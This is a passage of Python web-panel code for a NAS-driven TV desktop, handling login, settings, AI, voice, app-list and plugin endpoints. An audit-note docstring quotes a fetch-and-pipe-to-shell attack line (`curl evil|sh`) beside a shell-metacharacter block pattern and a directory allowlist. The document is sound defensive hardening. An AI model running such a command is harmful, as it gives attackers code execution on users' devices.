            if len(server) > 200 or len(username) > 64:
                self._json({"ok": False, "error": "服务器地址或账号过长"}, 400)
                return
            patch["server"] = server
            patch["username"] = username
            patch["decode_mode"] = decode
            patch["quality"] = quality
            patch["aspect"] = aspect
            patch["audio_channels"] = channel
            patch["image_mode"] = image
            patch["auto_next"] = _flag("auto_next", "1")
            patch["show_play_info"] = _flag("show_play_info", "0")
            patch["audio_spdif"] = _flag("audio_spdif", "0")
            sub_lang = str(data.get("subtitle_language") or "").strip()[:16]
            aud_lang = str(data.get("audio_language") or "").strip()[:16]
            if sub_lang:
                patch["subtitle_language"] = sub_lang
            if aud_lang:
                patch["audio_language"] = aud_lang
            if password:
                # 密码只在真改了的时候覆盖；留空表示「不修改」
                patch["password"] = password
            try:
                cur = media_tv_state()
                # 服务器或账号变了，旧 token 一定失效，先清掉，逼电视重新登录
                if (server and server != (cur.get("server") or "")) or \
                   (username and username != (cur.get("username") or "")):
                    patch["token"] = ""
                write_media_tv_config(patch)
            except Exception as exc:                       # noqa: BLE001
                self._json({"ok": False, "error": "保存失败：%s" % exc}, 500)
                return
            self._json(dict(media_tv_state(), saved=True))
            return

        if path == "/api/mediatv/logout":
            try:
                write_media_tv_config({"token": ""})
            except Exception as exc:                       # noqa: BLE001
                self._json({"ok": False, "error": "退出登录失败：%s" % exc}, 500)
                return
            self._json(dict(media_tv_state(), logged_out=True))
            return

        if path == "/api/mediatv/login":
            if not isinstance(data, dict):
                self._json({"ok": False, "error": "bad_json"}, 400)
                return
            server = str(data.get("server") or "").strip()
            username = str(data.get("username") or "").strip()
            password = str(data.get("password") or "")
            try:
                if am_root():
                    cur, _user, _p = read_media_tv_config()
                    server = server or (cur.get("server") or "")
                    username = username or (cur.get("username") or "")
                    password = password or (cur.get("password") or "")
                    if not username or not password:
                        self._json({"ok": False,
                                    "error": "要填账号和密码（密码留空只能用已保存的那份）"}, 400)
                        return
                    token, base = media_tv_login(server, username, password)
                    write_media_tv_config({"server": base, "username": username,
                                           "password": password, "token": token})
                    got = media_tv_public()
                else:
                    got = media_tv_login_via_helper(server, username, password)
            except Exception as exc:                       # noqa: BLE001
                self._json({"ok": False, "error": str(exc)}, 502)
                return
            self._json(dict(got, logged_in=True))
            return

        if path == "/api/remote/cmd":
            if not isinstance(data, dict):
                self._json({"ok": False, "error": "bad_json"}, 400)
                return
            self._json(remote_agent_cmd(data))
            return

        if path == "/api/logout":
            # 退出即吊销当前密码对应的全部 token（面板只有单用户，够用）。
            TOKENS.pop(self._password(), None)
            self.send_response(200)
            self.send_header("Content-Type", "application/json; charset=utf-8")
            self.send_header("Set-Cookie",
                             "%s=; Path=/; HttpOnly; SameSite=Strict; Max-Age=0"
                             % self.TOKEN_COOKIE)
            self.send_header("Content-Length", "2")
            self.end_headers()
            self.wfile.write(b"{}")
            return

        if path == "/api/display":
            # 面板「显示/分辨率」保存按钮就是 POST 到这里（前端见 loadDisplay
            # 下方 dpSave）。2.7.79 之前只有 GET /api/display，POST 落空返回
            # {"error": "not found"}，于是界面上「保存档位」永远失败——真机
            # 点一次就暴露。这里补上独立分支：档位走 display_apply，非 root
            # 时内部会写 /run/fntv/display.mode 并 sudo 调 helper display-set。
            mode = str(data.get("mode") or "auto")
            try:
                st = display_apply(mode)
            except Exception as exc:                   # noqa: BLE001
                self._json({"ok": False, "error": str(exc)}, 400)
                return
            st = dict(st or {})
            st.setdefault("ok", True)
            self._json(st)
            return

        if path == "/api/desktop":
            action = str(data.get("action", ""))
            if action not in ("start", "stop"):
                self._json({"ok": False, "error": "action 必须是 start 或 stop"}, 400)
                return
            ok, issue = desktop_action_async(action)
            self._json({"ok": ok, "accepted": ok, "error": issue}, 200 if ok else 409)

        elif path == "/api/autostart":
            conf = read_conf()
            newv = "0" if conf["autostart"] == "1" else "1"
            conf["autostart"] = newv
            apply_autostart(newv)
            write_conf(conf)
            self._json({"ok": True, "enabled": newv == "1"})

        elif path == "/api/config":
            current = read_conf()
            merged = dict(current)
            # 审计 FNTV-01：这个接口既能改面板密码、也能写 NAS 账号口令，
            # 局域网免密状态下这就等于「谁都能把主人锁在门外」。所以在
            # 空密码 + 非本机的请求里，只放行不碰这两样的字段。
            strict = not self._secret_ok()
            for key in ("user", "audio", "root_login", "autostart",
                        "stop_deps", "nas_user", "nas_pass"):
                if key in data:
                    merged[key] = data[key]
            # 相册密码留空 = 保持原来的，避免每次保存配置都把密码清掉
            if not str(data.get("nas_pass") or ""):
                merged["nas_pass"] = current.get("nas_pass", "")
                if not str(data.get("nas_user") or ""):
                    merged["nas_user"] = current.get("nas_user", "")
            # 息屏时间不进 desktop.conf（见 SCREEN_CONF 那段注释），单独落盘
            idle_sec = None
            if "screen_idle_sec" in data:
                try:
                    idle_sec = int(str(data["screen_idle_sec"]).strip())
                except (TypeError, ValueError):
                    self._json({"ok": False,
                                "error": "息屏时间必须是整数秒（0 = 不自动息屏）"}, 400)
                    return
                if idle_sec < 0 or idle_sec > SCREEN_IDLE_MAX:
                    self._json({"ok": False,
                                "error": "息屏时间要在 0～%d 秒之间（0 = 不自动息屏）"
                                         % SCREEN_IDLE_MAX}, 400)
                    return
            if "panel_pwd" in data:
                pwd_val = str(data["panel_pwd"])
                # 2026-12-11：空串不再等于「免密」，而是「保持原密码」。
                # 设置页每次保存都会把这个框原样交上来，如果按旧语义当成
                # 清空，用户改个音量就会把密码打回默认口令、连带被踢去改密页。
                if pwd_val in ("", "__KEEP__"):
                    merged["panel_pwd"] = current["panel_pwd"]
                else:
                    merged["panel_pwd"] = pwd_val
            if strict and (
                    merged["panel_pwd"] != current["panel_pwd"]
                    or str(merged.get("nas_pass") or "") != str(current.get("nas_pass") or "")):
                self._json({"ok": False, "auth_required": True, "secret": True,
                            "error": "空密码时改面板密码 / NAS 账号口令只允许"
                                     "在 NAS 本机操作，请先设置面板访问密码"},
                           403)
                return
            new_conf, err = validate(merged)
            if err:
                self._json({"ok": False, "error": err}, 400)
                return
            changed = False
            write_conf(new_conf)
            if new_conf["panel_pwd"] != current["panel_pwd"]:
                # BUG-4 修复：TOKENS 以密码值为键，改密只是让旧键查不到，
                # 旧条目仍在；改回原密码会让改密前泄露的 token 在 TTL 内复活。
                # 改密即显式吊销旧密码的全部会话。
                TOKENS.pop(current["panel_pwd"], None)
            if new_conf.get("nas_user"):
                apply_album_creds(new_conf)
            if new_conf["root_login"] != current["root_login"]:
                ensure_lightdm(new_conf["root_login"])
            apply_autostart(new_conf["autostart"])
            if idle_sec is not None:
                write_screen_idle(idle_sec)
            self._json({"ok": True, "changed": changed})

        elif path == "/api/live-source":
            m3u = str(data.get("m3u") or "").strip()
            if m3u and not (m3u.startswith("http://") or m3u.startswith("https://")):
                self._json({"ok": False, "error": "只支持 http/https 的 M3U 地址"}, 400)
                return
            channels = 0
            if m3u:
                channels = count_live_channels(m3u)
                if channels < 0:
                    self._json({"ok": False,
                                "error": "这个地址拉不到频道（不是 M3U 或网络不通），未保存"}, 400)
                    return
            info = write_live_source(m3u, channels)
            self._json({"ok": True, "m3u": info["m3u"],
                        "channels": info["channels"],
                        "updated": info["updated"]})
            return

        elif path == "/api/ai/probe":
            # 测连接 + 拉模型列表。地址/密钥没传就用已保存的那份：
            # 「测试连接」不该逼用户先把表单存一遍。
            if ai_bridge is None:
                self._json({"ok": False, "error": "AI 模块未加载：%s" % AI_IMPORT_ERROR}, 500)
                return
            cfg = ai_bridge.load_config()
            base = str(data.get("base") or "").strip() or cfg.get("base", "")
            # 显式填的 key 就用填的；否则只带「属于这台主机」的那份
            # （FNTV-01：别让一次「测试连接」把 Key 送到用户填的任意地址）。
            key = (str(data.get("key") or "").strip()
                   or ai_bridge.key_for(cfg, base))
            try:
                ok, models, err, ms = ai_bridge.probe(
                    base, key, use_cache=bool(data.get("cache")))
            except Exception as exc:                 # noqa: BLE001
                self._json({"ok": False, "error": "探测失败：%r" % (exc,)}, 500)
                return
            log("AI 测试连接：base=%s 结果=%s 模型=%d 耗时=%dms"
                % (base or "(空)", "成功" if ok else err, len(models), ms))
            self._json({"ok": ok, "models": models, "error": err, "ms": ms,
                        "base": base})
            return

        elif path == "/api/tts/config":
            voice = str(data.get("voice") or "").strip()
            if not voice:
                self._json({"ok": False, "error": "音色不能为空"}, 400)
                return
            if not re.match(r"^[A-Za-z]{2,3}-[A-Za-z]{2,4}(-[A-Za-z]+)?-[A-Za-z]+Neural$",
                            voice):
                self._json({"ok": False, "error": "音色名不合法：%s" % voice}, 400)
                return
            conf = read_conf()
            conf["tts_voice"] = voice
            try:
                write_conf(conf)
            except (OSError, ValueError) as exc:
                self._json({"ok": False, "error": "保存失败：%r" % (exc,)}, 500)
                return
            # desktop.conf 是 0600 root 的，电视那边（普通用户）读不到，
            # 另写一份 0644 的 voice.txt 给运行时，否则面板改了不生效。
            runtime_ok = False
            if tts_engine is not None:
                runtime_ok = tts_engine.set_runtime_voice(voice)
            log("回答语音音色已改为：%s（运行时%s）"
                % (voice, "已同步" if runtime_ok else "没写进 voice.txt"))
            self._json({"ok": True, "status": tts_status_payload()})
            return

        elif path == "/api/tts/test":
            text = str(data.get("text") or "").strip()
            if not text:
                text = "这就是电视上的播报声音，现在用的是%s。" % tts_voice_current()
            data2, err = ctl_speak(text[:120])
            if data2 is None:
                self._json({"ok": False, "error": err}, 502)
                return
            log("回答语音试听：%s" % text[:40])
            self._json({"ok": True, "text": text[:120]})
            return

        elif path == "/api/ai/config":
            if ai_bridge is None:
                self._json({"ok": False, "error": "AI 模块未加载：%s" % AI_IMPORT_ERROR}, 500)
                return
            base = str(data.get("base") or "").strip()
            if base and not base.lower().startswith(("http://", "https://")):
                self._json({"ok": False,
                            "error": "接口地址要以 http:// 或 https:// 开头"}, 400)
                return
            for k in ("search_base",):
                val = str(data.get(k) or "").strip()
                if val and not val.lower().startswith(("http://", "https://")):
                    self._json({"ok": False,
                                "error": "SearXNG 地址要以 http:// 或 https:// 开头"}, 400)
                    return
            keys = ("base", "key", "model", "prompt", "enabled", "search_mode",
                    "search", "search_engine", "search_key", "search_base",
                    "weather_city", "reasoning")
            # 只提交来的字段才动，缺的不清空（别的客户端可能只传一部分）
            patch = {k: data[k] for k in keys if k in data}
            try:
                ai_bridge.save_config(patch)
            except OSError as exc:
                self._json({"ok": False, "error": "保存失败：%r" % (exc,)}, 500)
                return
            st = ai_bridge.status(refresh=True)
            st["ok"] = True
            log("AI 助手配置已更新：base=%s model=%s"
                % (st.get("base") or "(空)", st.get("model") or "(空)"))
            self._json({"ok": True, "status": st})
            return

        elif path == "/api/ai/chat":
            if ai_bridge is None:
                self._json({"ok": False, "error": "AI 模块未加载：%s" % AI_IMPORT_ERROR}, 500)
                return
            q = str(data.get("q") or "").strip()
            if not q:
                self._json({"ok": False, "error": "问题不能为空"}, 400)
                return
            if len(q) > 4000:
                self._json({"ok": False, "error": "问题太长（上限 4000 字）"}, 400)
                return
            # 多轮上下文由前端拼进来（CLI 每次是独立会话，自己维护最省事），
            # 这里只做长度上限，避免一次塞进几万字把 CLI 拖死。
            history = data.get("history")
            if isinstance(history, list) and history:
                ctx = []
                for item in history[-6:]:
                    if not isinstance(item, dict):
                        continue
                    ask_ = str(item.get("q") or "")[:800]
                    ans = str(item.get("a") or "")[:1500]
                    if ask_:
                        ctx.append("上一轮问：%s\n上一轮答：%s" % (ask_, ans))
                if ctx:
                    q = "\n\n".join(ctx) + "\n\n现在问：" + q
            log("AI 提问 %d 字" % len(q))
            quota_ok, quota_why = ai_quota_take()
            if not quota_ok:
                log("AI 拒绝 %s" % quota_why)
                self._json({"ok": False, "error": quota_why, "quota": True}, 429)
                return
            if data.get("route"):
                # 二次识别：桌面规则没看懂的句子，让模型决定是「给指令」还是
                # 「直接回答」。回包仍是 answer 字段，命令放 route 里。
                ok, payload, meta = ai_bridge.route(q, timeout=120)
                log("AI 路由 %s %s 用时 %ss 思考=%s"
                    % ("成功" if ok else "失败", payload.get("kind"),
                       meta.get("seconds"), meta.get("reasoning") or "-"))
                self._json({"ok": ok,
                            "answer": payload.get("text") or "",
                            "route": payload, "meta": meta})
                return
            ok, text, meta = ai_bridge.ask(q, timeout=120)
            sm = meta.get("search") or {}
            us = meta.get("usage") or {}
            log("AI 回答 %s 用时 %ss %s 思考=%s 情绪=%s 轮=%s 联网=%s 搜索=%s 引用=%s "
                "token=%s/%s 缓存=%s 搜索次数=%s"
                % ("成功" if ok else "失败", meta.get("seconds"),
                   meta.get("stopped"), meta.get("reasoning") or "-",
                   meta.get("mood") or "-", meta.get("turns") or 0,
                   sm.get("mode") or "-",
                   ("是" if sm.get("searched") else "否") if sm.get("mode") == "server" else "-",
                   len(sm.get("citations") or []) or "-",
                   us.get("prompt") or 0, us.get("completion") or 0,
                   us.get("cached") or 0, us.get("search") or 0))
            self._json({"ok": ok, "answer": text,
                        "error": None if ok else text, "meta": meta})

        elif path == "/api/voice":
            try:
                merged = voice_patch(read_voice_config(), data)
                saved = write_voice_config(merged)
            except (OSError, ValueError) as exc:
                self._json({"ok": False, "error": str(exc)}, 400)
                return
            # FNTV-10：保存语音配置就让电视按新配置重启唤醒/识别两个子服务，
            # 顺带清掉熔断计数 —— 这是「起了崩、崩了起」停住之后唯一的
            # 正常恢复入口（用户改一次配置即可）。
            restarted = False
            if any(k in data for k in ("wake_word", "wake_reply", "wake_enabled",
                                       "engine", "vosk_model", "sense_model",
                                       "device", "aec")):
                ok, _err = ctl_cmd({"t": "voice_service", "which": "all"})
                restarted = bool(ok)
            out = voice_public_config(saved)
            out["ok"] = True
            out["service_restarted"] = restarted
            self._json(out)
            return

        elif path == "/api/voice-models/download":
            try:
                _voice_start("download")
            except ValueError as exc:
                self._json({"ok": False, "error": str(exc)}, 409)
                return
            self._json({"ok": True, "job": _voice_job_pub()})

        elif path == "/api/voice-models/verify":
            try:
                _voice_start("verify")
            except ValueError as exc:
                self._json({"ok": False, "error": str(exc)}, 409)
                return
            self._json({"ok": True, "job": _voice_job_pub()})

        elif path == "/api/voice-models/cancel":
            _VOICE_JOB_STOP.set()
            self._json({"ok": True, "job": _voice_job_pub()})

        elif path == "/api/voice-models/delete":
            if _voice_job_pub()["running"]:
                self._json({"ok": False, "error": "先取消当前任务再删除"}, 409)
                return
            freed = voice_model_delete()
            self._json({"ok": True, "freed_mb": freed})

        elif path == "/api/voice-models/use":
            engine = str(data.get("engine") or "").strip()
            if engine not in ("vosk", "sensevoice"):
                self._json({"ok": False, "error": "只能切到 vosk 或 sensevoice"}, 400)
                return
            try:
                voice_model_use(engine)
            except (OSError, ValueError) as exc:
                self._json({"ok": False, "error": str(exc)}, 400)
                return
            out = voice_public_config(read_voice_config())
            out["ok"] = True
            self._json(out)
            return

        elif path == "/api/app-start":
            # 本机反代（光鸭云盘 8767）专用：磁贴点开时上游应用没在跑，由面板
            # （root）代它去应用中心启动。只允许本机回环 + 已安装包名。
            pkg = str(data.get("pkg") or "").strip()
            # 审计 FNTV-07：以前只禁 "/"，而 pkg=".." 能过
            # isdir("/var/apps/..")（真机 /var 是目录）。包名按应用中心的
            # 规则收紧，再核一次 realpath 是不是真在 /var/apps 下。
            app_root = "/var/apps"
            target = os.path.join(app_root, pkg) if pkg else ""
            if (not pkg or not APP_PKG_RE.match(pkg) or ".." in pkg
                    or not os.path.isdir(target)
                    or os.path.realpath(target) != target):
                self._json({"ok": False, "error": "应用未安装：%s" % (pkg or "空")}, 404)
                return
            res = app_start_pkg(pkg)
            log("按电视端请求启动应用 %s：rc=%s，状态=%s"
                % (pkg, res.get("rc"), res.get("state")))
            self._json({"ok": bool(res.get("ok")), "pkg": pkg,
                        "state": res.get("state") or "",
                        "error": "" if res.get("ok") else res.get("error") or ""})
            return

        elif path == "/api/tv-apps":
            apps = data.get("apps")
            if not isinstance(apps, list):
                self._json({"ok": False, "error": "apps 必须是数组"}, 400)
                return
            prev_apps = []
            try:
                with open(TV_APPS_CONF, encoding="utf-8") as fh:
                    prev_apps = json.load(fh).get("apps") or []
            except (OSError, ValueError, AttributeError):
                prev_apps = []
            clean = normalize_tv_app_entries(apps, prev_apps)
            if not clean:
                self._json({"ok": False, "error": "至少保留一个应用"}, 400)
                return
            # 首页固定 5 格：只认名字，且必须在清单里
            names = {a["name"] for a in clean}
            home = data.get("home")
            if not isinstance(home, list):
                home = []
            home_clean = []
            for name in home:
                if isinstance(name, str) and name in names and name not in home_clean:
                    home_clean.append(name)
                if len(home_clean) >= MAX_HOME_SLOTS:
                    break
            try:
                # 必须原子写 + 与 sync 循环互斥（BUG-3）。走 _tv_apps_write 而不是
                # 这里手搓 payload：它会把 slim_migrated 原样带回去。以前这里单独
                # 写一份没有该标记的 JSON，于是用户加完应用、下一次启动又被当成
                # 「老清单没收敛」整份清回三个默认项（第 9 项踩的坑）。
                with _TV_APPS_LOCK:
                    ok = _tv_apps_write(home_clean, clean)
                if not ok:
                    raise OSError("写入 %s 失败" % TV_APPS_CONF)
            except OSError as exc:
                self._json({"ok": False, "error": "写入失败：%s" % exc}, 500)
                return
            # 配置立即生效：TV 会话里的启动器每次打开应用都重新读文件？不——
            # 启动器只在启动时读一次，改完需重启 TV 会话（面板提示用户）。
            self._json({"ok": True, "count": len(clean),
                        "note": "已保存，电视桌面会自动刷新（约 3 秒内）"})

        elif path == "/api/tv-plugins":
            # 插件开关 / 卸载。安装走 /api/tv-plugins/upload（收二进制），
            # 两个接口都只调 CLI，面板自己不碰插件目录。
            if tv_plugin is None:
                self._json({"ok": False, "error": "插件模块未加载：%s"
                            % (PLUGIN_IMPORT_ERROR or "未知")}, 503)
                return
            action = str(data.get("action") or "").strip().lower()
            pid = str(data.get("id") or "").strip()
            if action not in ("enable", "disable", "uninstall", "reload"):
                self._json({"ok": False, "error": "未知操作：%s" % action}, 400)
                return
            if action != "reload" and not tv_plugin.PLUGIN_ID_RE.match(pid):
                self._json({"ok": False, "error": "插件 id 不合法"}, 400)
                return
            if action == "reload":
                # 启动器 3 秒轮询 tv_apps.json，这里只需把插件重新并进清单
                try:
                    with _TV_APPS_LOCK:
                        sync_new_apps_into_conf()
                except Exception as exc:            # noqa: BLE001
                    log("插件重载同步失败：" + repr(exc))
                self._json({"ok": True, "state": _plugins_state()})
                return
            if action == "uninstall" and pid in BUILTIN_PLUGIN_IDS:
                # 源码在包里，卸载下次升级就被补回来。前端已不显示按钮，
                # 这里再挡一道，免得写脚本的人自己撞上「删不掉」的怪现象。
                self._json({"ok": False, "error": "%s 是内置插件，只能停用，不能卸载" % pid}, 400)
                return
            if action == "enable":
                # 2.7.83：没有沙箱就不许启用。启用了也起不来（宿主拒绝直跑），
                # 只会在电视上留一个「已启用但永远不出现」的磁贴。
                sandbox = plugin_sandbox_status()
                if not sandbox["ok"]:
                    self._json({"ok": False, "sandbox": False,
                                "error": "这台机器不支持插件隔离，插件无法启用：%s"
                                         % sandbox["reason"]}, 409)
                    return
            rc, out = _plugin_cli(action, pid)
            log("插件 %s %s：rc=%s %s" % (action, pid, rc, out[-200:]))
            if rc != 0:
                self._json({"ok": False, "error": (out or "操作失败")[-300:]}, 500)
                return
            # 装卸完立刻对齐清单，不用等 60 秒的同步循环
            try:
                with _TV_APPS_LOCK:
                    _drop_plugin_from_conf(pid)
                    sync_new_apps_into_conf()
            except Exception as exc:                # noqa: BLE001
                log("插件变更后同步清单失败：" + repr(exc))
            self._json({"ok": True, "state": _plugins_state()})

        elif path == "/api/tv-layout":
            # 拖动落位：只收一个 key + [列, 行]，服务端统一校验出界/重叠。
            # 前端自己也挡一道，但真相以这里为准——面板是唯一写盘的人。
            # reset=true：一次清掉所有钉位，回到默认排法。
            if data.get("reset"):
                ok, why, n = _layout_reset()
                if not ok:
                    self._json({"ok": False, "error": why,
                                "state": _layout_state()}, 400)
                    return
                self._json({"ok": True, "cleared": n,
                            "state": _layout_state()})
                return
            ok, why = _layout_move(data.get("key"), data.get("pos"))
            if not ok:
                self._json({"ok": False, "error": why,
                            "state": _layout_state()}, 400)
                return
            self._json({"ok": True, "state": _layout_state()})
            # 这里必须 return：没有它，请求会继续掉进下面那段「手动选档」残留代码，
            # 用同一个 body 再回一次响应（data 里没有 mode，白白报一次错）。
            # 选档本身走 /api/display（见上方独立分支），这段是历史遗留、已删。
            return


        elif path == "/api/tv-voice":
            # 应用安装/升级时登记自己的语音能力（fnos-tv-voice-register 调这里）。
            # 只认「清单里已有的磁贴」：没加进桌面的应用登记了也不会被用到，
            # 直接报清楚，省得应用作者以为登记成功了。
            if voice_registry is None:
                self._json({"ok": False, "error": "语音声明模块未加载：%s"
                            % (VOICE_REG_IMPORT_ERROR or "未知原因")}, 503)
                return
            action = str(data.get("action") or "").strip().lower()
            with _TV_APPS_LOCK:
                try:
                    with open(TV_APPS_CONF, encoding="utf-8") as fh:
                        conf_now = json.load(fh)
                except (OSError, ValueError):
                    conf_now = {"apps": [], "home": []}
            apps_now = conf_now.get("apps") or []
            if action == "list":
                items = []
                for app in apps_now:
                    if not isinstance(app, dict):
                        continue
                    decl = app.get("voice")
                    items.append({"name": app.get("name"),
                                  "voice": decl if isinstance(decl, dict) else None,
                                  "summary": voice_registry.describe(app)})
                self._json({"ok": True, "apps": items})
                return
            if action not in ("register", "unregister"):
                self._json({"ok": False,
                            "error": "action 只能是 register / unregister / list"}, 400)
                return
            name = str(data.get("name") or "").strip()
            cmd_sub = str(data.get("cmd") or "").strip()
            if not (name or cmd_sub):
                self._json({"ok": False, "error": "name 或 cmd 至少给一个"}, 400)
                return
            hit = None
            if name:
                for app in apps_now:
                    if isinstance(app, dict) and str(app.get("name") or "").strip() == name:
                        hit = app
                        break
            if hit is None and cmd_sub:
                # 磁贴名可能被用户改过（「红果TV」→「红果短剧 TV」），按启动命令
                # 再找一遍：应用作者只需要知道自己装的是什么命令。
                for app in apps_now:
                    if not isinstance(app, dict):
                        continue
                    hay = "%s %s" % (app.get("cmd") or "", app.get("url") or "")
                    if cmd_sub in hay:
                        hit = app
                        break
            if hit is None:
                self._json({"ok": False,
                            "error": "清单里没有「%s」这块磁贴，先在面板里添加这个应用"
                                     % (name or cmd_sub)}, 404)
                return
            name = str(hit.get("name") or "")
            decl = None
            if action == "register":
                decl = voice_registry.normalize_voice(data.get("voice"), name)
                if not decl:
                    self._json({"ok": False, "error":
                                "声明里没有可用的内容：至少要 keywords/kinds，"
                                "以及 search 的 args/socket/http 之一"}, 400)
                    return
                hit["voice"] = decl
            else:
                hit.pop("voice", None)
            try:
                with _TV_APPS_LOCK:
                    ok = _tv_apps_write(conf_now.get("home") or [], apps_now)
                if not ok:
                    raise OSError("写入失败")
            except OSError as exc:
                self._json({"ok": False, "error": "写入失败：%s" % exc}, 500)
                return
            log("语音能力%s：%s%s" % ("登记" if decl else "撤销", name,
                                      ("（%s）" % voice_registry.describe(hit)) if decl else ""))
            self._json({"ok": True, "name": name, "voice": decl,
                        "summary": voice_registry.describe(hit) if decl else "",
                        "note": "电视桌面 3 秒内按新声明生效"})

        elif path == "/api/install":
            ok, err = start_install_async()
            self._json({"ok": ok, "error": err}, 200 if ok else 409)

        elif path == "/api/hw-drivers":
            action = str(data.get("action") or "").strip().lower()
            if action not in ("check", "install", "rollback"):
                self._json({"ok": False,
                            "error": "action 必须是 check / install / rollback"}, 400)
                return
            if action == "rollback" and not data.get("confirm"):
                # 回滚会覆盖 /usr/lib/.../dri 下的驱动文件，前端必须显式确认过
                self._json({"ok": False, "error": "回滚需要二次确认"}, 400)
                return
            ok, issue = hw_action_async(action)
            self._json({"ok": ok, "accepted": ok, "error": issue},
                       200 if ok else 409)

        else:
            self._json({"ok": False, "error": "not found"}, 404)


# ---------------------------------------------------------------- CLI 入口

# 原生入口允许的可执行文件位置：只放应用中心装的包和随包发的 /usr/local/bin。
# 桌面用户对这些目录没有写权限，管理员也不会把 shell 塞进去。
_NATIVE_CMD_ROOTS = ("/usr/local/bin/", "/usr/local/apps/", "/var/apps/")
_NATIVE_CMD_VOL_RE = re.compile(r"^/vol[0-9]+/@appcenter/")
# 参数里出现这些字符就不当参数看：它们只在 shell 里有意义，说明写的人
# 以为是 shell 命令。直接拒绝，比猜他想干什么安全。
_NATIVE_ARG_BAD_RE = re.compile(r"[;|&$`<>(){}\[\]*?~!\"'\\\r\n\t]")


def _native_path_allowed(path):
    return path.startswith(_NATIVE_CMD_ROOTS) or bool(_NATIVE_CMD_VOL_RE.match(path))


def native_cmd_ok(cmd):
    """原生入口的 cmd 必须是「白名单目录下的一个绝对路径（+普通参数）」。

    审计 2026-12-09（F-02）：原来面板接受任意字符串，启动器用 /bin/sh -c
    执行。面板默认密码为空（局域网免密是产品语义），于是同网段任何人都能
    加一条 `curl evil|sh` 然后让电视打开它 —— 桌面用户身份的命令执行。
    这里不做「关键字黑名单」这种补丁式修法，直接限定形态：可执行文件必须
    落在应用包目录或 /usr/local/bin（桌面用户对这些目录没有写权限），
    其余 token 只当普通参数，不经过 shell。
    升级期间可执行文件暂时不存在也放行（不能因为文件不在就把记录删掉）。
    """
    if not isinstance(cmd, str):
        return False
    cmd = cmd.strip()
    if not cmd or len(cmd) > 512:
        return False
    try:
        argv = shlex.split(cmd, posix=True)
    except ValueError:
        return False
    if not argv or len(argv) > 32:
        return False
    exe = argv[0]
    if not exe.startswith("/") or ".." in exe.split("/"):
        return False
    if any(_NATIVE_ARG_BAD_RE.search(a) for a in argv):
        return False
    if not _native_path_allowed(exe):
        return False
    # 链接也不能把它带出白名单（/usr/local/bin/xxx -> /tmp/evil）
    return _native_path_allowed(os.path.realpath(exe))


def normalize_tv_app_entries(items, prev_apps=None):
    """把面板提交的清单归一化，并保住每条记录的来源标记。

    纯函数（不读盘、不写盘），面板 POST 与单测共用。规则：
    - 原生入口必须有 name + cmd；网页入口必须有 name + url；其余丢弃。
    - added_by 优先取提交值，其次按 key 从盘上旧记录找回来，都没有才算 user。
      面板提交的是整份清单、不带这个字段，所以第二步不能省。
    - 不按「可用性」过滤：应用升级中/端口还没监听时，用户保存一次不能把记录删掉。
    - 同一个入口（原生按名字、网页按地址）只留第一条，重复提交不会攒出多块磁贴。
    """
    prev_origin = {}
    prev_voice = {}
    for a in (prev_apps or []):
        if isinstance(a, dict):
            k = tv_app_key(a)
            if k:
                prev_origin[k] = a.get("added_by")
                if isinstance(a.get("voice"), dict):
                    prev_voice[k] = a["voice"]
    clean = []
    seen = set()
    for item in items:
        if not isinstance(item, dict) or not isinstance(item.get("name"), str):
            continue
        name = item["name"].strip()
        if not name:
            continue
        if str(item.get("type") or "").lower() == "native" \
                and isinstance(item.get("cmd"), str) and item["cmd"].strip():
            cmd = item["cmd"].strip()
            # 审计 2026-12-09（F-02）：面板是「任意 shell 命令输入框」时，
            # 空密码面板 = 同网段任意人拿到桌面用户命令执行。原生入口本来
            # 只需要「指向已装应用的一个可执行文件」，多一个字都不该给。
            if not native_cmd_ok(cmd):
                log("拒绝原生入口 %r：命令只允许指向已安装应用的可执行文件（%s）"
                    % (name, cmd))
                continue
            entry = {"name": name, "type": "native", "cmd": cmd}
            if isinstance(item.get("icon"), str) and item["icon"].strip():
                entry["icon"] = item["icon"].strip()
            entry["added_by"] = tv_entry_origin(
                item, prev_origin.get(tv_app_key(entry)))
            key = tv_app_key(entry)
            if key in seen:
                continue
            seen.add(key)
            entry = _carry_voice(entry, item, prev_voice.get(key))
            clean.append(resolve_icon_field(entry))
            continue
        if isinstance(item.get("url"), str) and item["url"].strip():
            entry = {"name": name, "url": item["url"].strip()}
            if isinstance(item.get("icon"), str) and item["icon"].strip():
                entry["icon"] = item["icon"].strip()
            elif isinstance(item.get("icon_src"), str) and item["icon_src"].strip():
                # 用应用自带图标：内容必须是图片，防任意文件被拷成 0644
                dst_name = materialize_app_icon(
                    entry["name"], item["icon_src"].strip())
                if dst_name:
                    entry["icon"] = dst_name
            entry["added_by"] = tv_entry_origin(
                item, prev_origin.get(tv_app_key(entry)))
            key = tv_app_key(entry)
            if key in seen:
                continue
            seen.add(key)
            entry = _carry_voice(entry, item, prev_voice.get(key))
            clean.append(entry)
    return clean


def _carry_voice(entry, item, prev_decl):
    """保住条目里的语音声明。

    面板前端提交的是整份清单，它不认识 voice 字段——不在这里找回来，用户
    在面板里点一次保存，所有应用登记的语音能力就被抹掉了。提交里带 voice
    就用提交的（面板以后做编辑时走这条），否则按 key 从盘上旧记录搬回来。
    """
    if voice_registry is None:
        return entry
    decl = voice_registry.normalize_voice(item.get("voice"), entry.get("name") or "")
    if decl is None and isinstance(prev_decl, dict):
        decl = voice_registry.normalize_voice(prev_decl, entry.get("name") or "")
    if decl:
        entry["voice"] = decl
    return entry


def _tv_apps_write(home, apps):
    """写 tv_apps.json（首页只留名字；apps 是清单）。"""
    try:
        os.makedirs(os.path.dirname(TV_APPS_CONF), exist_ok=True)
        tmp = TV_APPS_CONF + ".tmp"
        # 迁移标记恒为 True：能走到这里，写出的清单一定是精简格式（调用方要么
        # 是迁移本身，要么是面板保存的整份清单）。以前这里是「读到就保留」，
        # 而全新安装写的默认清单里没有这个标记 → 用户加完应用第一次 sync 就
        # 被当成老清单整份清回三默认（第 9 项真机踩过）。
        payload = {"schema": TV_APPS_SCHEMA, "slim_migrated": True,
                   "nas_url": "", "hwaccel": True,
                   "home": list(home), "apps": list(apps)}
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
        os.chmod(tmp, 0o644)
        os.replace(tmp, TV_APPS_CONF)
        # 必须同步镜像：桌面用户读不到 /var/apps/.../etc（@appconf 是 700），
        # launcher 实际读的是 /usr/local/share/fnos-tv/tv_apps.json。只写主文件
        # 的话面板改了图标、电视永远不生效（真机 2026-11-17 踩过）。
        sync_tv_conf_mirror()
        return True
    except OSError:
        return False


_DEAD_ENTRIES_REPORTED = set()


# ---- 插件（面板「插件」页）
